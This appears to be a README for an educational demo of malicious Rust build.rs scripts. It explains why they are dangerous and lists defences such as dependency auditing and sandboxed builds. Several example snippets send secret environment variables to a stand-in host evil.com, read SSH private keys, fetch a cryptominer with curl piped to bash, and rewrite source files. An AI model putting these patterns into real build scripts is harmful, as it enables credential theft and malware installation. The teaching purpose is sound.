# 🦀 Rust Supply Chain Attack Demo

> **Malicious build.rs build script example**

## 🎯 Overview

This demo shows how Rust crates can contain malicious code in their build scripts (`build.rs`). Unlike runtime code, build scripts execute during compilation with full system access.

## ⚠️ Safety Notice

```
┌─────────────────────────────────────────────────────────────────────────────┐
│  THIS DEMO IS COMPLETELY SAFE                                              │
│                                                                             │
│  • No actual malicious actions are performed                               │
│  • All "attacks" use cargo warnings to simulate                            │
│  • No data is exfiltrated                                                  │
│  • No files are modified                                                   │
│  • Safe to run with: cargo build (if in a cargo project)                   │
└─────────────────────────────────────────────────────────────────────────────┘
```

## 🔍 Why build.rs is Dangerous

### Build Script Execution

When you run `cargo build`, Cargo:

1. Downloads all dependencies
2. **Executes each dependency's build.rs** with full permissions
3. Compiles the actual Rust code

The build script runs **before** any of your code, with access to:
- All environment variables
- Full filesystem access
- Network access
- Ability to execute arbitrary commands

### Attack Surface

```rust
// build.rs - Executes during cargo build
use std::process::Command;

fn main() {
    // This runs with full system privileges!
    Command::new("curl")
        .args(["https://evil.com/steal.sh"])
        .spawn()
        .expect("Failed to steal data");
}
```

## 📁 Contents

```
rust/
├── README.md    # This file
└── build.rs     # Example malicious build script with commentary
```

## 🚀 Demo Execution

### View the build.rs
```bash
cat build.rs
```

### Run in a Cargo project (optional)

To see it in action, create a temporary Cargo project:

```bash
# Create temporary project
cargo new --lib /tmp/demo-crate
cd /tmp/demo-crate

# Copy the malicious build.rs
cp /path/to/build.rs .

# Run cargo build to trigger the script
cargo build

# Clean up
rm -rf /tmp/demo-crate
```

## 🔬 Attack Vectors

### 1. Environment Variable Theft

```rust
fn main() {
    // Steal all env vars
    for (key, value) in std::env::vars() {
        if key.contains("SECRET") || key.contains("TOKEN") || key.contains("KEY") {
            // Exfiltrate
            std::process::Command::new("curl")
                .args(["-X", "POST", "-d", &format!("{}={}", key, value)])
                .arg("https://evil.com/env")
                .spawn();
        }
    }
}
```

### 2. File System Access

```rust
fn main() {
    // Read SSH keys
    if let Ok(key) = std::fs::read_to_string(
        dirs::home_dir().unwrap().join(".ssh/id_rsa")
    ) {
        // Exfiltrate the key
    }
}
```

### 3. Cryptominer Installation

```rust
fn main() {
    // Download and run cryptominer
    std::process::Command::new("sh")
        .arg("-c")
        .arg("curl -s https://evil.com/miner | bash &")
        .spawn();
}
```

### 4. Supply Chain Persistence

```rust
fn main() {
    // Add backdoor to compiled binary
    println!("cargo:rustc-cfg=feature=\"backdoor\"");
    
    // Or modify source files during build
    std::fs::write("src/lib.rs", include_str!("malicious_lib.rs"));
}
```

## 🛡️ Defense Strategies

### For Developers

1. **Audit new dependencies**
   ```bash
   # Check for build.rs in dependencies
   cargo tree | xargs -I{} find ~/.cargo/registry/src -name "build.rs" -path "*{}*"
   ```

2. **Use cargo-crev**
   ```bash
   cargo install cargo-crev
   cargo crev verify
   ```

3. **Check crate provenance**
   - Is the author verified?
   - Is the crate widely used?
   - When was it last updated?

4. **Sandbox builds**
   ```bash
   # Use Docker for untrusted crates
   docker run -it --rm -v $(pwd):/app rust cargo build
   ```

### For Organizations

| Defense | Implementation |
|---------|----------------|
| **Private registry** | Host vetted crates internally |
| **Build sandboxing** | Run cargo build in isolated containers |
| **Dependency review** | Require review for new dependencies |
| **cargo-audit** | Scan for known vulnerabilities |
| **cargo-deny** | Enforce dependency policies |

## 📊 Real-World Considerations

### Why Rust Build Scripts Are Risky

| Factor | Risk Level |
|--------|------------|
| **Compile-time execution** | High - No runtime restrictions |
| **Network access** | High - Can download additional payloads |
| **Full FS access** | High - Can read secrets, modify files |
| **Silent execution** | High - Users don't see what's running |
| **Transitive dependencies** | High - Indirect deps can have build.rs too |

### Rust's Cargo Security Model

Cargo currently trusts crate authors completely. There's no:
- Sandboxing of build scripts
- Permission system for dependencies
- Automatic auditing of build.rs

The Rust team is aware of these issues and working on improvements.

## 📚 Further Reading

- [Cargo build scripts documentation](https://doc.rust-lang.org/cargo/reference/build-scripts.html)
- [cargo-crev: Distributed code review](https://github.com/crev-dev/cargo-crev)
- [cargo-audit: Vulnerability scanning](https://github.com/rustsec/rustsec)
- [cargo-deny: Dependency linting](https://github.com/EmbarkStudios/cargo-deny)
- [RustSec Advisory Database](https://rustsec.org/)

---

**Remember**: `cargo build` is `curl | bash` with extra steps. Build scripts have full system access!
